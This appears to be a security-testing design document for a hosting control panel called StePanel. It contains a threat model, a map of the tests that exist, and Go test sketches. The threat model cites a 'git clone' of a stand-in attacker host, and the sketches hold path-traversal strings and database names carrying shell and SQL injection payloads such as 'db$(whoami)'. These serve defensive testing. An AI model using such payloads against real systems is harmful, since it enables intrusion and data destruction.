# Adversarial Testing: Prove Safety Under Hostile Conditions

## Philosophy

StePanel touches root, deletes data, restores data, and runs customer code.

**Test assumption**: Every input is hostile. Every execution environment is compromised. Every feature fails safely or fails loudly.

Not: "This is probably safe."  
Yes: "This fails safely under adversarial input."

## Threat Model

### Compromised Customer Code
```
Customer pushes: git clone https://attacker.com/backdoor
StePanel executes: git clone, npm install, php composer
Threat: Attacker code runs with site privileges
Defense: Process isolation, read-only base filesystem, network constraints
```

### Compromised Dependencies
```
Customer uses: pip install some-popular-package
Attacker publishes: same-popular-package v2.0.1 (malicious)
StePanel installs: malicious version
Threat: Attacker code runs as site user
Defense: Pinned versions, signature verification, no-index installs
```

### Leaked API Token
```
Attacker has: stp_...
Threat: Delete sites, restore arbitrary backups, create databases
Defense: Token expiration, scoped permissions, rate limiting, audit logging
```

### Path Traversal
```
Attacker uploads: backup with ../../etc/passwd
StePanel extracts: overwrites system files
Threat: System compromise
Defense: Reject ../, absolute paths, symlinks; ensureInside() validation
```

### Symlink Attack
```
Attacker creates: /data/sites/attacker-site/www/real -> /etc
StePanel restores: deletes symlink's target
Threat: System file deletion
Defense: O_NOFOLLOW, refuse symlink parents, per-file validation
```

## Coverage map

The code blocks under "Test Categories" are illustrative sketches of the
attack each category covers; their function names are not repository tests.
This table names the tests that actually exist on `main` (verified
2026-10-02):

| Area | Status | Repository tests |
|------|--------|------------------|
| Path traversal and absolute paths | Covered | `adversarial_test.go`: `TestArchivePathTraversal`, `TestPathTraversalAbsolute`; `cpmove_test.go`: `TestExtractArchiveRejectsTraversalAndLinkEntries` |
| Symlinks | Covered | `adversarial_test.go`: `TestArchiveSymlink`; `internal/sites`: `TestDeleteRefusesSymlinkedSite`, `TestCloneRejectsSymlinkWithoutPublishingDestination` |
| Duplicate and colliding archive paths | Covered | `internal/archivesafe`: `TestPathSetRejectsDuplicatesAndCollisions`; `internal/importer`: `TestAnalyzerAndExecutorRejectDuplicateAndCollidingPaths`; `cpmove_test.go`: `TestCPMoveRejectsDuplicateAndCollidingEntries` |
| Hard links planted in a site tree before a root ownership change | Covered (installed host) | `deploy/lab/sitectl-acl-smoke.sh`: a hard link in the document root to a root-owned file makes `stepanel-sitectl seal` refuse and the file keeps its owner; the installer pins `fs.protected_hardlinks=1` and `fs.protected_symlinks=1`, which stop an account from creating such links at all. The helper check is not atomic with the `chown -R` that follows, so the kernel setting is the primary control |
| Symlinks planted in the extraction destination | Covered | `internal/archivesafe`: `TestExtractorDoesNotFollowPlantedSymlinks` |
| Decompression and directory bombs | Covered | `adversarial_test.go`: `TestArchiveDecompressionBomb`; `internal/importer`: `TestDirectoryBombProtection`, `TestMemoryBombProtectionInInspection` |
| Cross-tenant access | Covered | `tenant_isolation_test.go`: `TestTenantIsolationMatrix`, `TestCrossTenantDenialIsAudited`, `TestFilesystemIsolationParentTraversal`, `TestDatabaseCredentialIsolation` |
| Error messages do not reveal other tenants' resources | Covered | `tenant_isolation_test.go`: `TestErrorMessageLeakageDoesNotRevealResourceExistence`, `TestAuditLogDoesNotLeakCrossTenantTargets` |
| API token scopes | Covered | `api_token_scopes_test.go`: `TestAPITokenScopeEnforcement`; `api_tokens_test.go`: `TestCustomerAPIScopeGatesDeployAction` |
| Privilege escalation to administrator | Covered | `privilege_escalation_test.go`: `TestPrivilegeEscalationPrevention`, `TestNoImplicitAdminEscalation` |
| CSRF | Covered | `csrf_protection_test.go`: `TestCSRFProtectionUsesRealAuthenticatedHandler`, `TestCSRFProtectionUsesRealBearerAuthentication`; `auth_test.go`: `TestAuthSessionAndCSRF` |
| Cross-site restore | Covered | `adversarial_test.go`: `TestCrossSiteRestoreBlocked` |
| Database name validation | Covered | `adversarial_test.go`: `TestDatabaseNameValidation`, `TestDatabaseNameAllowlist`; `internal/rootbroker`: `TestValidateDatabaseName` |
| Recovery journals | Covered | `recovery_test.go`: `TestDatabaseRecoveryJournalSurvivesProcessKill`; `internal/rootbroker`: `TestCreationJournalPersistsReloadsAndCleansUp`; `crash_drill_test.go` (SIGKILL at every boundary) |
| Container image allowlist | Covered | `adversarial_test.go`: `TestContainerImageAllowlist` |
| Server-originated requests (SSRF) | Covered | `internal/safehttp`: `TestClientRefusesLoopbackAtConnectTime`, `TestClientRevalidatesRedirects`; `task_webhook_test.go`: `TestTaskWebhookEnforcesPolicyAtConnectTime` |
| Secrets kept out of support bundles | Covered | `support_bundle_test.go`: `TestSupportBundleIsRedactedAndContainsOperationalEvidence` |
| Fuzzing | Covered | `fuzz_test.go`: `FuzzSafeUser`, `FuzzValidBackupName`, `FuzzManagedDatabaseIdentifier`; `cpmove_test.go`: `FuzzSafeArchivePath`; `environment_test.go`: `FuzzEnvironmentPersistenceBoundary`; `internal/rootbroker/fuzz_test.go`: `FuzzValidateRequest` (root broker request decoding and validation), `FuzzValidateFilePath` |
| Expired API tokens | Covered | `api_tokens_test.go`: `TestExpiredAPITokenIsRejected` (store and middleware, including a token expiring at the current second) |
| Build runner network | Partial | `release_pipeline_test.go`: `TestPipelineBuildArgsPassesNetworkMode` checks the runner's network mode argument only |
| Tenant workload network isolation | Not provided | Site code (PHP, tasks, workers) shares the host network and can reach loopback and private addresses; task units deny only cloud metadata ranges |
| Site user privilege escalation on the host | Not covered | Relies on Unix users, systemd sandboxing, and kernel hardening; no repository test |

## Test Categories

The Go snippets below show the intent of each test. Most are sketches whose names
do not exist in the tree; the coverage map above names the real tests.

### 1. Input Validation Tests

**Path Escapes**:
```go
testCases := []string{
    "../../../etc/passwd",
    "/../etc/passwd",
    "/etc/passwd",
    "./../../etc/passwd",
    "etc/passwd/../../../passwd",
}
for _, path := range testCases {
    _, err := safePath(rootDir, path)
    if err == nil {
        t.Fatalf("path escape not rejected: %s", path)
    }
}
```

**Symlinks**:
```go
testCases := []struct{
    name string
    setup func() string
}{
    {
        name: "symlink parent",
        setup: func() string {
            os.Symlink("/etc", "root/link")
            return "root/link/file"
        },
    },
    {
        name: "symlink chain",
        setup: func() string {
            os.Symlink("../../../", "root/a")
            return "root/a/file"
        },
    },
}
```

**Archive Path Traversal**:
```go
// Create malicious tar: archive containing ../../etc/passwd
tar := createMaliciousTarWithTraversal("../../etc/passwd")
err := extractArchive(tar, rootDir)
if err == nil {
    t.Fatal("traversal not rejected")
}
// Verify system files untouched
verifySystemFilesUntouched()
```

**Null Bytes**:
```go
testCases := []string{
    "file\x00.txt",
    "path\x00/to/file",
    "\x00root",
}
for _, path := range testCases {
    _, err := safePath(rootDir, path)
    if err == nil {
        t.Fatalf("null byte not rejected: %q", path)
    }
}
```

### 2. Authorization Boundary Tests

**Cross-Tenant Access Denial** (sketch; see the coverage map):
```go
// Verify: customer alice cannot read bob's resources
func TestCrossTenantAccessDenied(t *testing.T) {
    alice := createCustomer(t, "alice")
    bob := createCustomer(t, "bob")
    
    // Alice tries to access Bob's site environment
    r := newRequest(alice.Token, "GET", "/api/sites/environment/bob-site")
    status := handleSiteEnvironment(r)
    
    if status != http.StatusForbidden {
        t.Fatalf("cross-tenant access not denied: %d", status)
    }
}
```

**API Token Scope Enforcement** (sketch; see the coverage map):
```go
// Verify: site:read token cannot deploy
func TestAPITokenScopeEnforcement(t *testing.T) {
    token := createToken("site:read") // read-only scope
    
    // Try to deploy (requires deploy:write)
    r := newRequest(token, "POST", "/api/sites/git-deploy")
    status := handleGitDeploy(r)
    
    if status != http.StatusForbidden {
        t.Fatalf("scope violation not rejected: %d", status)
    }
}
```

**Privilege Escalation Prevention** (sketch; see the coverage map):
```go
// Verify: customer cannot claim to be admin
func TestPrivilegeEscalationPrevention(t *testing.T) {
    customer := createCustomer(t, "alice")
    
    // Try to access admin endpoint with customer token
    r := newRequest(customer.Token, "GET", "/api/admin/users")
    status := handleAdminUsers(r)
    
    if status != http.StatusForbidden {
        t.Fatalf("privilege escalation not prevented: %d", status)
    }
}
```

**CSRF Token Protection** (sketch; see the coverage map):
```go
// Verify: POST without CSRF token is rejected from browser
func TestCSRFTokenRequired(t *testing.T) {
    // Browser session (not API token)
    session := createBrowserSession(t)
    
    // POST without X-CSRF-Token header
    r := newRequest(session, "POST", "/api/sites/create")
    r.Header.Del("X-CSRF-Token")
    status := handleSiteCreate(r)
    
    if status != http.StatusForbidden {
        t.Fatalf("CSRF token not enforced: %d", status)
    }
}
```

**Error Message Privacy** (sketch; see the coverage map):
```go
// Verify: error messages don't reveal resource existence
func TestErrorMessagePrivacy(t *testing.T) {
    alice := createCustomer(t, "alice")
    
    // Try to access non-existent site
    r := newRequest(alice.Token, "GET", "/api/sites/nonexistent")
    response := handleSiteEnvironment(r)
    
    // Error should not say "site not found" (leaks existence)
    if strings.Contains(response.Body, "not found") {
        t.Fatal("error message leaks resource existence")
    }
}
```

### 3. Privilege Boundary Tests

**Privilege Escalation Prevention**:
```go
// Try: can compromised site user become root?
func TestSiteUserCannotEscalatePrivilege(t *testing.T) {
    // Create site user
    siteUser := createSiteUser(t, "testsite")
    
    // Run command as site user
    cmd := exec.Command("sudo", "-u", siteUser, "id")
    output, _ := cmd.Output()
    
    // Verify still unprivileged
    if strings.Contains(string(output), "uid=0") {
        t.Fatal("site user escalated to root")
    }
}
```

**File Permission Enforcement**:
```go
// Verify: site user cannot read other site's data
func TestSiteIsolation(t *testing.T) {
    site1 := createSite(t, "site1")
    site2 := createSite(t, "site2")
    
    // Try to read site2 from site1
    cmd := exec.Command("cat", 
        filepath.Join(site2.DataDir, "private.txt"))
    cmd.Env = append(os.Environ(), "USER="+site1.User)
    
    if cmd.Run() == nil {
        t.Fatal("site isolation broken")
    }
}
```

### 4. Archive Extraction Tests

**Decompression Bomb**:
```go
// Create: 1GB file compressed to 1MB
// Try: extract with 100MB limit
func TestDecompressionBombRejected(t *testing.T) {
    bomb := createDecompressionBomb(1 * 1024 * 1024 * 1024) // 1GB
    
    _, err := extractArchiveWithLimit(bomb, 100 * 1024 * 1024)
    if err == nil {
        t.Fatal("decompression bomb not rejected")
    }
}
```

**Symlink Extraction**:
```go
// Create: tar containing symlink
// Try: extract
func TestSymlinksRejected(t *testing.T) {
    tarFile := createTarWithSymlink("link", "../../../etc/passwd")
    
    _, err := extractArchive(tarFile, rootDir)
    if err == nil {
        t.Fatal("symlink not rejected")
    }
}
```

**Absolute Paths**:
```go
// Create: tar with /etc/passwd entry
// Try: extract
func TestAbsolutePathsRejected(t *testing.T) {
    tar := createTarWithPath("/etc/passwd")
    
    _, err := extractArchive(tar, rootDir)
    if err == nil {
        t.Fatal("absolute path not rejected")
    }
}
```

### 5. Network Isolation Tests

**Helper Network Isolation**:
```go
// Verify: helper cannot reach external networks
func TestHelperNetworkIsolated(t *testing.T) {
    // Run helper in isolated network
    helper := startHelperWithNetworkConstraints()
    
    // Try to download package
    req := &PipInstallRequest{
        Package: "malicious-package",
    }
    
    // Should fail: no network access
    _, err := helper.Handle(req)
    if err == nil {
        t.Fatal("network access not blocked")
    }
}
```

**Container Image Pull Restriction**:
```go
// Verify: only allowed registries can be pulled
func TestContainerRegistryAllowlist(t *testing.T) {
    allowedRegistries := map[string]bool{
        "docker.io": true,
        "ghcr.io": true,
        "quay.io": true,
    }
    
    testCases := []struct{
        image string
        allowed bool
    }{
        {"nginx", true}, // implicit docker.io
        {"ghcr.io/user/image", true},
        {"attacker.com/malware", false},
        {"localhost:5000/internal", false},
    }
    
    for _, tc := range testCases {
        allowed := isAllowedRegistry(tc.image)
        if allowed != tc.allowed {
            t.Fatalf("%s: expected %v, got %v", tc.image, tc.allowed, allowed)
        }
    }
}
```

### 6. Backup/Restore Safety Tests

**Restore Doesn't Break Recovery**:
```go
// Verify: restoring backup doesn't make site unrecoverable
func TestRestorePreservesRecoveryJournal(t *testing.T) {
    site := createSite(t, "testsite")
    journal := createRecoveryJournal(site)
    
    // Restore backup
    backup := createBackup(site)
    restoreBackup(site, backup)
    
    // Verify recovery journal still valid
    if !isRecoveryJournalValid(journal) {
        t.Fatal("restore corrupted recovery journal")
    }
}
```

**Restore Respects Tenant Boundaries**:
```go
// Verify: can't restore site1's backup into site2
func TestCrossSiteRestoreBlocked(t *testing.T) {
    site1 := createSite(t, "site1")
    site2 := createSite(t, "site2")
    
    backup1 := createBackup(site1)
    
    // Try to restore site1's backup into site2
    err := restoreBackup(site2, backup1)
    if err == nil {
        t.Fatal("cross-site restore not blocked")
    }
}
```

### 7. Database Safety Tests

**SQL Injection Prevention**:
```go
// Database names and users shouldn't allow injection
func TestDatabaseNameValidation(t *testing.T) {
    testCases := []string{
        "normal_db",
        "db_with_123",
        "'; DROP TABLE users; --",
        "db$(whoami)",
        "db`whoami`",
        "../../../etc/passwd",
    }
    
    for _, name := range testCases {
        err := validateDatabaseName(name)
        if name[:1] == "n" && err != nil {
            t.Fatalf("valid name rejected: %s", name)
        }
        if name[:1] != "n" && err == nil {
            t.Fatalf("invalid name accepted: %s", name)
        }
    }
}
```

### 8. API Token Safety Tests

**Token Leakage Prevention**:
```go
// Verify: token never logged or exposed
func TestTokenNotExposedInLogs(t *testing.T) {
    token := createToken()
    
    // Use token in API call
    response := makeAPICall(token, "/api/sites")
    
    // Verify token not in logs
    logs := readLogs()
    if strings.Contains(logs, token) {
        t.Fatal("token exposed in logs")
    }
    
    // Verify token not in response
    if strings.Contains(response, token) {
        t.Fatal("token exposed in response")
    }
}
```

**Legacy Token Expiration**: covered by `legacy_token_cutoff_test.go`
(a dormant legacy token is refused and revoked at the hard cutoff; use
shortly before the cutoff does not extend it; legacy tokens are refused
without a deprecation policy) and `internal/auth/legacy_token_deprecation_test.go`.

## Continuous Adversarial Testing

### Fuzzing
```go
// Fuzz archive path handling
func FuzzArchiveExtraction(f *testing.F) {
    f.Add([]byte{})
    f.Add([]byte("PK\x03\x04")) // ZIP header
    f.Add([]byte("\x1f\x8b\x08")) // gzip header
    
    f.Fuzz(func(t *testing.T, data []byte) {
        // Should never panic, always fail safely
        _, _ = extractArchive(data, "/tmp/test")
    })
}
```

### Continuous Scanning
```
CI Pipeline:
1. Run all adversarial tests
2. Fuzz critical paths (archive, paths, auth)
3. Verify no privilege escalation
4. Check network isolation
5. Validate recovery safety
```

## Success Criteria

These are the goals adversarial testing works toward. Current status is in
the coverage map above:

- Malicious archive, path, and identifier inputs are rejected (covered).
- Tenants cannot read or change each other's resources through StePanel (covered).
- Server-originated requests cannot reach internal addresses (covered).
- Recovery journals stay valid across interruption (covered for the tested operations).
- Backups are proven restorable at archive level by default; when
  `STEPANEL_RECOVERY_PROOF_COMMAND` is configured, rehearsal additionally
  requires database import, service activation, and an application HTTP probe.
- Tenant workloads are network-isolated (not provided today).
- Expired tokens are rejected (covered).

---

**Test everything. Trust nothing. Fail safely.**
